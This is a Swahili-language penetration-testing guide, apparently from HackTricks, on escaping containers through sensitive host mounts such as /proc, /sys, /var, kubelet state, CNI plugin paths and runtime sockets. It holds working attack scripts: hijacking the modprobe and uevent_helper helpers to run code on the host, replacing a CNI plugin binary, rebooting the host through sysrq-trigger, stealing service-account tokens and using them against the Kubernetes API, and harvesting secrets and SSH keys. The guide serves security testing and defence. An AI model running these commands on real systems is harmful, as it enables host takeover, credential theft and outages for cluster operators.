# <span class="translation-source-anchor" id="sensitive-host-mounts"></span>Vipachio vya Mfumo-mwenyeji Vinavyohitaji Tahadhari

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Muhtasari

Vipachio vya mfumo-mwenyeji ni miongoni mwa maeneo muhimu zaidi ya vitendo yanayoweza kutumiwa kutoroka kwenye kontena, kwa sababu mara nyingi hubatilisha mwonekano wa mchakato uliotengwa kwa uangalifu na kuufanya uone rasilimali za mfumo-mwenyeji moja kwa moja. Hatari haipo kwenye `/` pekee. Vipachio vya kuunganisha vya `/proc`, `/sys`, `/var`, soketi za mazingira ya utekelezaji, hali inayosimamiwa na kubelet, au njia zinazohusiana na vifaa vinaweza kufichua vidhibiti vya kernel, vitambulisho vya ufikiaji, mifumo ya faili ya kontena jirani, na violesura vya usimamizi wa mazingira ya utekelezaji.

Ukurasa huu umetenganishwa na kurasa za ulinzi mahususi kwa sababu modeli ya matumizi mabaya inahusisha maeneo mengi. Kipachio cha mfumo-mwenyeji kinachoweza kuandikwa ni hatari kwa sehemu kutokana na nafasi za majina za vipachio, kwa sehemu kutokana na nafasi za majina za watumiaji, kwa sehemu kutokana na kiwango cha ulinzi cha AppArmor au SELinux, na kwa sehemu kutokana na njia mahususi ya mfumo-mwenyeji iliyofichuliwa. Kukichukulia kama mada yake yenyewe hurahisisha zaidi kuchanganua eneo la mashambulizi.

Pia linganisha saraka ya mfumo-mwenyeji inayoweza kuandikwa na njia inayolingana ndani ya kila kontena. Ikiwa imepachikwa juu ya saraka ya hati za kuanzisha zinazoweza kutekelezwa, mtumiaji wa mfumo-mwenyeji mwenye mapendeleo ya chini anaweza kuweka msimbo ambao sehemu ya kuingilia ya kontena yenye mapendeleo ya juu itapakia litakapowashwa upya tena. Thibitisha chanzo na lengwa halisi la kipachio cha kuunganisha, ruhusa za kuandika na kutafuta kwenye saraka, mzunguko wa sehemu ya kuingilia na hitaji la faili inayoweza kutekelezwa, UID ya mazingira ya utekelezaji, na kichochezi halisi cha kuwasha upya. UID 0 ya kontena si UID 0 ya mfumo-mwenyeji moja kwa moja; upangaji wa nafasi ya majina ya mtumiaji na sera ya vipachio huamua athari kwa mfumo-mwenyeji. Ukaguzi wa kutazama tu unapaswa kuripoti njia na ruhusa bila kuandika hati au kuwasha upya mzigo wa kazi.

Kontena la Linux linaweza kuwa ndani ya VM ya usimamizi inayoshiriki sehemu ya mfumo tofauti wa faili wa mfumo-mwenyeji wa Windows. [Saraka za pamoja za VirtualBox](https://docs.oracle.com/en/virtualization/virtualbox/7.1/user/guestadditions.html) ni mojawapo ya njia ambazo faili za mfumo-mwenyeji huonekana ndani ya mashine-mgeni, lakini root katika VM hiyo bado ni utambulisho tofauti na wa msimamizi wa Windows. Ikiwa sehemu hiyo inafichua ufunguo binafsi wa SSH wa mtumiaji unaoweza kusomeka, uchukulie kama kidokezo cha taarifa za kuingia: thibitisha kipachio halisi kinachounganishwa na mfumo-mwenyeji, umiliki na ufikiaji wa ufunguo, akaunti inayolingana, na sera **inayotumika** ya funguo zilizoidhinishwa ya seva ya SSH ya Windows kabla ya kuhitimisha kwamba inaruhusu kuingia kwenye mfumo-mwenyeji. OpenSSH ya kisasa ya [Windows](https://learn.microsoft.com/en-us/windows-server/administration/openssh/openssh_keymanagement) kwa kawaida hutumia faili tofauti ya `administrators_authorized_keys` kwa akaunti za wasimamizi. Usijumuishe maudhui ya funguo binafsi kwenye matokeo ya kawaida ya uorodheshaji; metadata ya kipachio na njia ya ufunguo inatosha kwa uchunguzi wa awali wa kutazama tu.

## <span class="translation-source-anchor" id="proc-exposure"></span>Ufichuaji wa `/proc`

procfs ina taarifa za kawaida za michakato na pia violesura vya udhibiti wa kernel vyenye athari kubwa. Kwa hiyo, kipachio cha kuunganisha kama `-v /proc:/host/proc` au mwonekano wa kontena unaofichua vipengele vya proc visivyotarajiwa vinavyoweza kuandikwa kinaweza kusababisha ufichuaji wa taarifa, kunyimwa huduma, au utekelezaji wa msimbo moja kwa moja kwenye mfumo-mwenyeji.

Njia muhimu zaidi za procfs ni pamoja na:

- `/proc/sys/kernel/core_pattern`
- `/proc/sys/kernel/modprobe`
- `/proc/sys/vm/panic_on_oom`
- `/proc/sys/fs/binfmt_misc/` (hasa `register` na `status`)
- `/proc/config.gz`
- `/proc/sysrq-trigger`
- `/proc/kmsg`
- `/proc/kallsyms`
- `/proc/[pid]/mem`
- `/proc/kcore`
- `/proc/sched_debug`
- `/proc/[pid]/mountinfo`

### <span class="translation-source-anchor" id="abuse"></span>Matumizi Mabaya

Anza kwa kuangalia ni vipengele vipi muhimu vya procfs vinavyoonekana au vinavyoweza kuandikwa:

```bash
for p in \
  /proc/sys/kernel/core_pattern \
  /proc/sys/kernel/modprobe \
  /proc/sys/fs/binfmt_misc/status \
  /proc/sys/fs/binfmt_misc/register \
  /proc/sysrq-trigger \
  /proc/kmsg \
  /proc/kallsyms \
  /proc/kcore \
  /proc/sched_debug \
  /proc/1/mountinfo \
  /proc/config.gz; do
  [ -e "$p" ] && ls -l "$p"
done
```

Njia hizi zinavutia kwa sababu tofauti. `core_pattern`, `modprobe`, na `binfmt_misc` zinaweza kuwa njia za kutekeleza msimbo kwenye seva pangishi zinapoweza kuandikwa. `kallsyms`, `kmsg`, `kcore`, na `config.gz` ni vyanzo muhimu vya uchunguzi wa awali kwa ajili ya kutumia udhaifu wa kernel. `sched_debug` na `mountinfo` hufichua muktadha wa michakato, cgroup na mfumo wa faili unaoweza kusaidia kujenga upya mpangilio wa seva pangishi kutoka ndani ya kontena.

Manufaa ya kiutendaji ya kila njia ni tofauti, na kuzichukulia zote kana kwamba zina athari sawa hufanya upembuzi kuwa mgumu:

- `/proc/sys/kernel/core_pattern`
  Ikiwa inaweza kuandikwa, hii ni mojawapo ya njia zenye athari kubwa zaidi za procfs kwa sababu kernel hutekeleza kishughulikiaji cha bomba baada ya hitilafu. Kontena linaloweza kuelekeza `core_pattern` kwenye programu hasidi iliyohifadhiwa kwenye overlay yake au kwenye njia iliyowekwa ya seva pangishi mara nyingi linaweza kupata uwezo wa kutekeleza msimbo kwenye seva pangishi. Tazama pia [read-only-paths.md](protections/read-only-paths.md) kwa mfano maalum.
- `/proc/sys/kernel/modprobe`
  Njia hii hudhibiti msaidizi wa userspace anayetumiwa na kernel inapohitaji kuita mantiki ya kupakia moduli. Ikiwa inaweza kuandikwa kutoka ndani ya kontena na kutafsiriwa katika muktadha wa seva pangishi, inaweza kuwa njia nyingine ya kutekeleza msimbo kwenye seva pangishi. Inavutia hasa ikiunganishwa na njia ya kuanzisha matumizi ya msaidizi huyo.
- `/proc/sys/vm/panic_on_oom`
  Kwa kawaida hii si njia rahisi ya kutoroka, lakini inaweza kusababisha kunyimwa huduma kwa seva pangishi nzima kwa kubadili hali za OOM kuwa tabia ya kernel kusitisha kwa hitilafu.
- `/proc/sys/fs/binfmt_misc`
  Ikiwa kiolesura cha usajili kinaweza kuandikwa, mshambulizi anaweza kusajili kishughulikiaji cha thamani maalum ya kichawi na kupata utekelezaji katika muktadha wa seva pangishi faili inayolingana inapotekelezwa.
- `/proc/config.gz`
  Ni muhimu kwa upembuzi wa udhaifu wa kernel. Husaidia kubaini mifumo midogo, hatua za kupunguza athari, na vipengele vya hiari vya kernel vilivyowezeshwa bila kuhitaji metadata ya vifurushi vya seva pangishi.
- `/proc/sysrq-trigger`
  Hutumika zaidi kusababisha kunyimwa huduma, lakini kwa kiwango kikubwa sana. Inaweza kuwasha upya, kusababisha hitilafu ya kernel, au kuvuruga seva pangishi mara moja kwa njia nyingine.
- `/proc/kmsg`
  Hufichua ujumbe wa bafa ya mzunguko ya kernel. Ni muhimu kwa kutambua aina ya seva pangishi, kuchanganua hitilafu, na katika baadhi ya mazingira kufichua taarifa zinazosaidia kutumia udhaifu wa kernel.
- `/proc/kallsyms`
  Ni muhimu inapoweza kusomwa kwa sababu hufichua taarifa za alama za kernel zilizohamishwa nje na inaweza kusaidia kushinda dhana za kubahatisha anwani wakati wa kutengeneza mbinu za kutumia udhaifu wa kernel.
- `/proc/[pid]/mem`
  Hii ni kiolesura cha moja kwa moja cha kumbukumbu ya mchakato. Ikiwa mchakato lengwa unaweza kufikiwa kwa masharti yanayohitajika ya aina ya ptrace, huenda ikawezekana kusoma au kurekebisha kumbukumbu ya mchakato mwingine. Athari halisi hutegemea sana vitambulisho vya mtumiaji, `hidepid`, Yama na vizuizi vya ptrace, kwa hiyo hii ni njia yenye nguvu lakini yenye masharti.
- `/proc/kcore`
  Hufichua mwonekano wa kumbukumbu ya mfumo unaofanana na picha ya msingi. Faili hii ni kubwa na si rahisi kuitumia, lakini ikiwa inaweza kusomwa kwa kiwango cha maana, hiyo inaashiria kuwa kumbukumbu ya seva pangishi imefichuliwa kwa kiwango hatari.
- `/dev/kmem` na `/dev/mem`
  Hivi ni violesura vya kihistoria vya **kifaa** vya ufikiaji wa moja kwa moja wa kumbukumbu vyenye athari kubwa, wala si faili za procfs. Katika mifumo mingi ya kisasa havipo au vina vizuizi vikali, lakini kontena linaloweza kufungua nakala iliyowekwa kutoka kwa seva pangishi linapaswa kuchukulia ufichuaji huo kuwa hatari sana. Vikague pamoja na vipandikizi vingine nyeti vya `/dev` badala ya kutafuta njia za `/proc/kmem` au `/proc/mem` ambazo hazipo.
- `/proc/sched_debug`
  Huvujisha taarifa za upangaji wa ratiba na kazi ambazo zinaweza kufichua utambulisho wa michakato ya seva pangishi hata wakati mwonekano mwingine wa michakato unaonekana kuwa umefichwa zaidi kuliko ilivyotarajiwa.
- `/proc/[pid]/mountinfo`
  Ni muhimu sana kubaini upya mahali halisi ambako kontena liko kwenye seva pangishi, ni njia zipi zinaungwa mkono na overlay, na kama kipandikizi kinachoweza kuandikwa kinalingana na maudhui ya seva pangishi au safu ya kontena pekee.

Ikiwa `/proc/[pid]/mountinfo` au maelezo ya overlay yanaweza kusomeka, yatumie kupata njia ya mwenyeji ya mfumo wa faili wa kontena:

```bash
cat /proc/self/mountinfo | head -n 50
mount | grep overlay
```

Amri hizi ni muhimu kwa sababu mbinu kadhaa za kutekeleza msimbo kwenye mwenyeji huhitaji kubadilisha njia iliyo ndani ya kontena kuwa njia inayolingana kwa mtazamo wa mwenyeji.

### <span class="translation-source-anchor" id="example-preparing-a-modprobe-helper-path"></span>Mfano: Kuandaa Njia ya Kisaidizi cha `modprobe`

Ikiwa `/proc/sys/kernel/modprobe` inaweza kuandikwa kutoka ndani ya kontena na njia ya kisaidizi inatafsiriwa katika muktadha wa mwenyeji, inaweza kuelekezwa upya kwenye mzigo wa programu unaodhibitiwa na mshambulizi. Saraka ya juu ya overlay lazima itatuliwe kwa mtazamo wa mwenyeji, na matokeo ya uthibitisho lazima yaandikwe tena kwenye safu hiyo hiyo ya kontena inayoonekana kwa mwenyeji, ikiwa kontena pia halijaweka `/tmp` ya mwenyeji:

```bash
[ -w /proc/sys/kernel/modprobe ] || exit 1
host_path=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
[ -n "$host_path" ] || exit 1
original_modprobe=$(cat /proc/sys/kernel/modprobe)
cat > /tmp/modprobe-payload <<EOF
#!/bin/sh
id > "$host_path/tmp/modprobe.out"
EOF
chmod +x /tmp/modprobe-payload
echo "$host_path/tmp/modprobe-payload" > /proc/sys/kernel/modprobe
cat /proc/sys/kernel/modprobe
# Run only an authorized, lab-specific helper trigger here.
cat /tmp/modprobe.out
printf '%s\n' "$original_modprobe" > /proc/sys/kernel/modprobe
```

Kichochezi halisi hutegemea lengwa na tabia ya kernel, na hakijakisiwa kimakusudi. Rejesha thamani ya awali kabla ya kuondoka kwenye maabara. Jambo muhimu ni kwamba njia ya kisaidizi inayoweza kuandikwa inaweza kuelekeza mwito wa baadaye wa kisaidizi cha kernel kwenye maudhui ya njia ya mwenyeji yanayodhibitiwa na mshambulizi. Kukosekana kwa `upperdir` ya overlay, njia ambayo mwenyeji hawezi kuitatua, mount ya sysctl ya kusoma tu, au kernel ambayo haiiti kamwe kisaidizi kilichochaguliwa huvunja mnyororo huu.

### <span class="translation-source-anchor" id="full-example-kernel-recon-with-kallsyms-kmsg-and-configgz"></span>Mfano Kamili: Uchunguzi wa Kernel kwa `kallsyms`, `kmsg` na `config.gz`

Ikiwa lengo ni kutathmini uwezekano wa kunyonywa kwa udhaifu badala ya kutoroka mara moja:

```bash
head -n 20 /proc/kallsyms 2>/dev/null
dmesg 2>/dev/null | head -n 50
zcat /proc/config.gz 2>/dev/null | egrep 'IKCONFIG|BPF|USER_NS|SECCOMP|KPROBES' | head -n 50
```

Amri hizi husaidia kubaini kama taarifa muhimu za alama zinaonekana, kama ujumbe wa hivi karibuni wa kernel unafichua hali ya kuvutia, na ni vipengele au hatua gani za kupunguza hatari za kernel zimejumuishwa wakati wa uundaji. Athari kwa kawaida si kutoroka moja kwa moja, lakini zinaweza kufupisha sana uchunguzi wa udhaifu wa kernel.

### <span class="translation-source-anchor" id="full-example-sysrq-host-reboot"></span>Mfano Kamili: Kuwasha Upya Mwenyeji kwa SysRq

Ikiwa `/proc/sysrq-trigger` inaweza kuandikwa na inafikia mwonekano wa mwenyeji:

```bash
echo b > /proc/sysrq-trigger
```

Athari yake ni kuwasha upya mwenyeji mara moja. Huu si mfano wa hila, lakini unaonyesha wazi kwamba ufichuaji wa procfs unaweza kuwa hatari zaidi sana kuliko ufichuaji wa taarifa.

## <span class="translation-source-anchor" id="sys-exposure"></span>Ufichuaji wa `/sys`

sysfs hufichua kiasi kikubwa cha hali ya kernel na vifaa. Baadhi ya njia za sysfs ni muhimu hasa kwa utambuzi wa mfumo, ilhali nyingine zinaweza kuathiri utekelezaji wa visaidizi, tabia ya vifaa, usanidi wa moduli za usalama, au hali ya programu dhibiti.

Njia za sysfs zenye thamani kubwa ni pamoja na:

- `/sys/kernel/uevent_helper`
- `/sys/class/thermal`
- `/sys/kernel/vmcoreinfo`
- `/sys/kernel/security`
- `/sys/firmware/efi/vars`
- `/sys/firmware/efi/efivars`
- `/sys/kernel/debug`

Njia hizi ni muhimu kwa sababu tofauti. `/sys/class/thermal` inaweza kuathiri tabia ya udhibiti wa joto na hivyo uthabiti wa mwenyeji katika mazingira yaliyofichuliwa vibaya. `/sys/kernel/vmcoreinfo` inaweza kufichua taarifa za dampu ya ajali na mpangilio wa kernel zinazosaidia utambuzi wa kina wa mwenyeji. `/sys/kernel/security` ni kiolesura cha `securityfs` kinachotumiwa na Linux Security Modules, kwa hiyo ufikiaji usiotarajiwa hapo unaweza kufichua au kubadilisha hali inayohusiana na MAC. Njia za vigeu vya EFI zinaweza kuathiri mipangilio ya kuwasha mfumo inayohifadhiwa kwenye programu dhibiti, na kuzifanya kuwa hatari zaidi kuliko faili za kawaida za usanidi. `debugfs` iliyo chini ya `/sys/kernel/debug` ni hatari hasa kwa sababu imekusudiwa kuwa kiolesura cha watengenezaji, chenye matarajio machache zaidi ya usalama kuliko API za kernel zilizoimarishwa kwa matumizi ya uzalishaji.

Kila ingizo la sysfs katika orodha hii hutegemea **kernel, usanidi na maunzi**. Nodi za sasa za mazingira yaliyoboreshwa kwa kawaida hazina kabisa `uevent_helper`, vigeu vya EFI na maingizo ya vifaa vya joto. Rekodi njia isiyokuwepo kama sharti la awali lisilotimizwa badala ya kudhani kwamba mfano kutoka kernel nyingine unatumika.

Amri muhimu za kukagua njia hizi ni:

```bash
find /sys/kernel/security -maxdepth 3 -type f 2>/dev/null | head -n 50
find /sys/kernel/debug -maxdepth 3 -type f 2>/dev/null | head -n 50
find /sys/firmware/efi -maxdepth 3 -type f 2>/dev/null | head -n 50
find /sys/class/thermal -maxdepth 3 -type f 2>/dev/null | head -n 50
cat /sys/kernel/vmcoreinfo 2>/dev/null | head -n 20
```

Kinachozifanya amri hizo zivutie:

- `/sys/kernel/security` inaweza kufichua ikiwa AppArmor, SELinux, au LSM nyingine inaonekana kwa namna ambayo ilipaswa kubaki kwenye seva pangishi pekee.
- `/sys/kernel/debug` mara nyingi ndilo jambo la kutia wasiwasi zaidi katika kundi hili. Ikiwa `debugfs` imewekewa mfumo wa faili na inaweza kusomwa au kuandikwa, tarajia eneo pana linaloelekezwa kwenye kernel, ambalo hatari yake halisi hutegemea nodi za utatuzi zilizowezeshwa.
- Kufichuka kwa vigezo vya EFI si jambo la kawaida sana, lakini kukitokea athari yake ni kubwa kwa sababu kunahusu mipangilio inayotegemea programu dhibiti badala ya faili za kawaida za wakati wa utekelezaji.
- `/sys/class/thermal` huhusu zaidi uthabiti wa seva pangishi na mwingiliano na maunzi, si njia rahisi ya kutoroka kwa mtindo wa shell.
- `/sys/kernel/vmcoreinfo` ni chanzo cha kutambua seva pangishi na kuchanganua kuharibika kwa mfumo, kinachofaa kuelewa hali ya chini kabisa ya kernel.

### <span class="translation-source-anchor" id="full-example-uevent_helper"></span>Mfano Kamili: `uevent_helper`

`/sys/kernel/uevent_helper` hutegemea kernel na usanidi, na haipo kwenye mifumo mingi ya sasa. Ikiwa ipo, inaweza kuandikwa, na kichochezi cha `uevent` kinachoweza kutumika kinapatikana, kernel inaweza kutekeleza programu saidizi inayodhibitiwa na mshambuliaji. Matokeo ya uthibitisho lazima yatumie njia inayoonekana kutoka kwenye mitazamo ya seva pangishi na kontena:

```bash
[ -w /sys/kernel/uevent_helper ] || exit 1
host_path=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
[ -n "$host_path" ] || exit 1
original_helper=$(cat /sys/kernel/uevent_helper)
cat > /evil-helper <<EOF
#!/bin/sh
id > "$host_path/output"
EOF
chmod +x /evil-helper
echo "$host_path/evil-helper" > /sys/kernel/uevent_helper
# This virtual-device path is a common lab trigger, but is not present everywhere.
uevent_file=/sys/class/mem/null/uevent
if [ ! -w "$uevent_file" ]; then
  printf '%s\n' "$original_helper" > /sys/kernel/uevent_helper
  echo "No writable, pre-approved uevent trigger was found" >&2
  exit 1
fi
echo change > "$uevent_file"
cat /output
printf '%s\n' "$original_helper" > /sys/kernel/uevent_helper
```

Sababu inayofanya hili lifanye kazi ni kwamba njia ya programu saidizi hutafsiriwa kwa mtazamo wa seva pangishi. Ikishachochewa, programu saidizi huendeshwa katika muktadha wa seva pangishi, si ndani ya kontena la sasa. `/sys/class/mem/null/uevent` ni kichochezi halisi kinachopatikana kwenye kernel zinazokionyesha; vifaa vingine vinaweza kuwa na faili zao za `uevent`, lakini usichague moja bila kutathmini kwenye maunzi halisi. Rejesha thamani ya awali kabla ya kuondoka kwenye maabara. Usiripoti mbinu hii kuwa inapatikana ikiwa faili ya programu saidizi au kichochezi kinachodhibitiwa hakipo.

## <span class="translation-source-anchor" id="var-exposure"></span>Kufichuka kwa `/var`

Kuweka `/var` ya seva pangishi ndani ya kontena mara nyingi hudharauliwa kwa sababu hakuvutii kwa kiwango cha kuweka `/`. Kwa vitendo, huenda kukatosha kufikia soketi za wakati wa utekelezaji, saraka za picha za kontena, ujazo wa podi zinazosimamiwa na kubelet, tokeni za akaunti za huduma zilizowekwa kwenye podi, na mifumo ya faili ya programu jirani. Kwenye nodi za kisasa, `/var` mara nyingi ndiko kunakopatikana hali ya kontena yenye manufaa zaidi kiutendaji.

### <span class="translation-source-anchor" id="kubernetes-example"></span>Mfano wa Kubernetes

Podi yenye `hostPath: /var` mara nyingi inaweza kusoma tokeni zilizowekwa kwenye podi za podi nyingine na maudhui ya picha za overlay:

```bash
find /host-var/ -type f -iname '*.env*' 2>/dev/null
find /host-var/ -type f -iname '*token*' 2>/dev/null | grep kubernetes.io
cat /host-var/lib/kubelet/pods/<pod-id>/volumes/kubernetes.io~projected/<volume>/token 2>/dev/null
```

Amri hizi ni muhimu kwa sababu husaidia kubaini kama mount inafichua data ya programu isiyo muhimu tu au vitambulisho vya ufikiaji wa klasta vyenye athari kubwa. Tokeni ya akaunti ya huduma inayoweza kusomwa inaweza kubadilisha mara moja utekelezaji wa msimbo wa ndani kuwa ufikiaji wa API ya Kubernetes.

Ikiwa tokeni ipo, thibitisha inachoweza kufikia badala ya kuishia tu kwa kugundua tokeni:

```bash
TOKEN=$(cat /host-var/lib/kubelet/pods/<pod-id>/volumes/kubernetes.io~projected/<volume>/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://kubernetes.default.svc/api
```

Athari hapa huenda ikawa kubwa zaidi kuliko ufikiaji wa nodi ya ndani. Tokeni yenye ruhusa pana za RBAC inaweza kubadilisha `/var` iliyowekwa kuwa hatari kwa klasta nzima.

### <span class="translation-source-anchor" id="docker-and-containerd-example"></span>Mfano wa Docker na containerd

Kwenye seva pangishi za Docker, data husika mara nyingi huwa chini ya `/var/lib/docker`, ilhali kwenye nodi za Kubernetes zinazotumia containerd inaweza kuwa chini ya `/var/lib/containerd` au njia maalum za snapshotter:

```bash
docker info 2>/dev/null | grep -i 'docker root\\|storage driver'
find /host-var/lib -maxdepth 5 -type f -iname '*.env*' 2>/dev/null | head -n 50
find /host-var/lib -maxdepth 8 -type f -iname 'index.html' 2>/dev/null | head -n 50
```

Ikiwa `/var` iliyowekwa inafichua maudhui yanayoweza kuandikwa ya picha ya programu nyingine, mshambuliaji anaweza kubadilisha faili za programu, kuweka maudhui ya wavuti, au kubadilisha hati za uanzishaji bila kugusa usanidi wa kontena la sasa.

Kwenye **mzigo wa majaribio unaoweza kutupwa**, maudhui ya picha yanayoweza kuandikwa yanaweza kuonyesha uchezewaji wa programu, urejeshaji wa siri, au uhamaji wa upande. Kwanza linganisha kitambulisho cha kontena la runtime na picha husika, na usihariri kamwe picha isiyohusika au ya uzalishaji:

```bash
echo '<html><body>pwned</body></html>' > /host-var/lib/containerd/io.containerd.snapshotter.v1.overlayfs/snapshots/<id>/fs/usr/share/nginx/html/index2.html 2>/dev/null
grep -Rni 'JWT_SECRET\\|TOKEN\\|PASSWORD' /host-var/lib 2>/dev/null | head -n 50
find /host-var/lib -type f \( -path '*/.ssh/*' -o -path '*/authorized_keys' \) 2>/dev/null | head -n 20
```

Amri hizi ni muhimu kwa sababu zinaonyesha makundi matatu makuu ya athari za `/var` iliyowekwa: kuchezea programu, kurejesha siri, na kuhamia kwenye mizigo ya kazi jirani.

Uandishi wa moja kwa moja wa snapshot hupita usimamizi wa kawaida wa hali ya runtime na unaweza kuharibu kontena au ushahidi. Ugunduzi wa kusoma pekee ulijaribiwa tena hapa hapa dhidi ya Docker `overlay2`: alama iliyoandikwa kwenye kontena jirani la muda ilionekana hapa chini ya `/var/lib/docker/overlay2/<id>/diff/`. Zuia urekebishaji halisi wa snapshot kwenye kontena la muda lililoundwa kwa ajili ya jaribio hilo pekee.

## <span class="translation-source-anchor" id="kubelet-state-plugins-and-cni-paths"></span>Hali ya Kubelet, Programu-jalizi na Njia za CNI

Uwekaji wa `/var/lib/kubelet`, `/opt/cni/bin`, au `/etc/cni/net.d` mara nyingi huwekwa wazi kupitia DaemonSet zenye haki za juu, mawakala wa CNI, programu-jalizi za nodi za CSI, waendeshaji wa GPU na zana saidizi za hifadhi. Uwekaji huu ni rahisi kupuuzwa kuwa ni “mabomba ya nodi”, lakini upo moja kwa moja kwenye njia ya utekelezaji wa podi mpya na mara nyingi huwa na vitambulisho vya kubelet, siri zilizowasilishwa, soketi za usajili na programu-jalizi za upande wa seva pangishi zinazoweza kutekelezwa.

Malengo yenye thamani kubwa ni pamoja na:

- `/var/lib/kubelet/pki`
- `/var/lib/kubelet/pods`
- `/var/lib/kubelet/device-plugins/kubelet.sock`
- `/var/lib/kubelet/pod-resources/kubelet.sock`
- `/var/lib/kubelet/plugins`
- `/var/lib/kubelet/plugins_registry`
- `/opt/cni/bin`
- `/etc/cni/net.d`

Amri muhimu za ukaguzi ni:

```bash
find /host-var/lib/kubelet -maxdepth 3 \( -type f -o -type s \) 2>/dev/null | \
  egrep 'pki|pods/.*/token|device-plugins|pod-resources|plugins(_registry)?' | head -n 100
ls -ld /host/opt/cni/bin /host/etc/cni/net.d 2>/dev/null
find /host/opt/cni/bin -maxdepth 1 -type f -perm /111 2>/dev/null
grep -RniE 'type|ipam|delegate' /host/etc/cni/net.d 2>/dev/null | head -n 50
```

Sababu za umuhimu wa njia hizi:

- `/var/lib/kubelet/pki` inaweza kufichua vyeti vya mteja vya kubelet na vitambulisho vingine vya ndani ya nodi ambavyo wakati mwingine vinaweza kutumiwa tena dhidi ya seva ya API au miisho ya TLS inayowasiliana na kubelet, kutegemea usanifu wa klasta.<sup>[[1]](#references)</sup>
- `/var/lib/kubelet/pods` mara nyingi huwa na tokeni za akaunti za huduma zilizowasilishwa na Siri zilizowekwa kwa podi jirani kwenye nodi hiyo hiyo.
- `/var/lib/kubelet/pod-resources/kubelet.sock` ni sehemu kuu ya uchunguzi, lakini ni muhimu sana: hufichua ni podi na kontena zipi zinazotumia GPU, hugepages, vifaa vya SR-IOV na rasilimali nyingine adimu za ndani ya nodi kwa sasa.<sup>[[1]](#references)</sup>
- `/var/lib/kubelet/device-plugins`, `/var/lib/kubelet/plugins`, na `/var/lib/kubelet/plugins_registry` hufichua programu-jalizi zipi za CSI, DRA na vifaa zimesakinishwa na ni soketi zipi ambazo kubelet inatarajiwa kuwasiliana nazo. Ikiwa saraka hizo zinaweza kuandikiwa badala ya kusomeka tu, ugunduzi huo huwa na uzito mkubwa zaidi.<sup>[[1]](#references)</sup>
- `/opt/cni/bin` na `/etc/cni/net.d` zipo moja kwa moja kwenye njia ya usanidi wa mtandao wa podi. Ufikiaji wa kuandikia hapo mara nyingi huwa njia ya kuchelewesha utekelezaji kwenye seva pangishi, badala ya kufichua usanidi tu.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="full-example-writable-optcnibin"></span>Mfano Kamili: `/opt/cni/bin` Inayoweza Kuandikiwa

Ikiwa saraka ya seva pangishi ya programu-jalizi ya CNI imewekwa kwa ruhusa za kusoma na kuandika, kubadilisha programu-jalizi kunaweza kutosha kupata utekelezaji kwenye seva pangishi wakati ujao kubelet itakapounda sandbox ya podi kwenye nodi hiyo:<sup>[[2]](#references)</sup>

```bash
plugin=$(find /host/opt/cni/bin -maxdepth 1 -type f -perm /111 | \
  grep -E '/(bridge|loopback|portmap|calico|flannel|cilium-cni)$' | head -n1)
[ -n "$plugin" ] || exit 1
mv "$plugin" "${plugin}.orig"
cat <<'EOF' > "$plugin"
#!/bin/sh
id > "$(dirname "$0")/.cni-triggered"
exec "$(dirname "$0")/$(basename "$0").orig" "$@"
EOF
chmod +x "$plugin"
echo "wait for the next pod scheduled on this node"
cat "$(dirname "$plugin")/.cni-triggered"
mv "${plugin}.orig" "$plugin"
rm -f "$(dirname "$plugin")/.cni-triggered"
```

Hii si ya haraka kama `docker.sock` iliyowekwa, lakini mara nyingi ni ya kweli zaidi kwenye podi za miundombinu ya Kubernetes zilizoathiriwa. Alama huandikwa karibu na programu-jalizi iliyowekwa ili kontena liweze kuipata hata bila kuweka mzizi wa seva pangishi au `/tmp` ya seva pangishi. Kifungashio huhifadhi hoja asilia na ingizo sanifu, kisha mfano hurejesha programu asilia ya utekelezaji. Jambo muhimu ni kwamba programu ya utekelezaji iliyorekebishwa baadaye hutekelezwa na mtiririko wa usanidi wa mtandao wa seva pangishi, si na kontena la sasa. Tumia nodi ya muda pekee kwa sababu kifungashio kisicho sahihi kinaweza kuzuia sandbox mpya za Podi kupata mtandao.

## <span class="translation-source-anchor" id="runtime-sockets"></span>Soketi za Runtime

Mara nyingi uwekaji nyeti wa seva pangishi hujumuisha soketi za runtime badala ya saraka nzima. Ni muhimu sana kiasi kwamba inafaa kuzitaja tena waziwazi hapa:

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/run/buildkit/buildkitd.sock
/var/run/kubelet.sock
/run/firecracker-containerd.sock
```

Tazama [runtime-api-and-daemon-exposure.md](runtime-api-and-daemon-exposure.md) kwa mtiririko kamili wa unyonyaji mara tu soketi mojawapo kati ya hizi inapowekwa.

Mfano wa haraka wa mwingiliano wa kwanza:

```bash
docker -H unix:///host/run/docker.sock version 2>/dev/null
ctr --address /host/run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///host/var/run/crio/crio.sock ps 2>/dev/null
```

Ikiwa mojawapo ya hizi itafaulu, njia kutoka “soketi iliyowekwa” hadi “kuanzisha kontena ndugu lenye mapendeleo zaidi” kwa kawaida huwa fupi zaidi kuliko njia yoyote ya kutoroka kwenye kernel.

Ufikiaji huo huo wa daemon unaweza pia kuweka **udumishaji wa ufikiaji kwenye seva pangishi**. Kontena saidizi lenye kiambatisho kinachoweza kuandikwa cha mzizi wa seva pangishi linaweza kupokea faili kupitia `docker cp`, kisha kutumia `docker exec` kuweka ufunguo wa SSH, kitengo cha huduma, au faili nyingine ya udumishaji wa ufikiaji chini ya njia ya seva pangishi iliyowekwa. Mpaka wa usalama ni mamlaka ya daemon ya kuunda kiambatisho cha seva pangishi; `docker cp` ni hatua ya kuweka faili kwa muda tu. Kagua kontena mpya zilizoundwa na uandishi kwenye njia za uthibitishaji au za uanzishaji za seva pangishi baada ya soketi ya runtime kufichuliwa.

## <span class="translation-source-anchor" id="writable-host-path-task-hijack"></span>Utekaji wa Kazi kupitia Njia Inayoweza Kuandikwa ya Seva Pangishi

Kiambatisho cha seva pangishi kinachoweza kuandikwa hakihitaji kufichua `/` ili kiwe hatari. Ikiwa njia iliyowekwa ina hati, faili za usanidi, ndoano, programu-jalizi, au faili zinazotumiwa baadaye na kazi iliyoratibiwa au huduma ya upande wa seva pangishi, kontena linaweza kubadilisha kile ambacho seva pangishi itatekeleza.

Mtiririko wa jumla wa ukaguzi:

```bash
mount | grep -E ' /host|/mnt|/shared|/opt|/var '
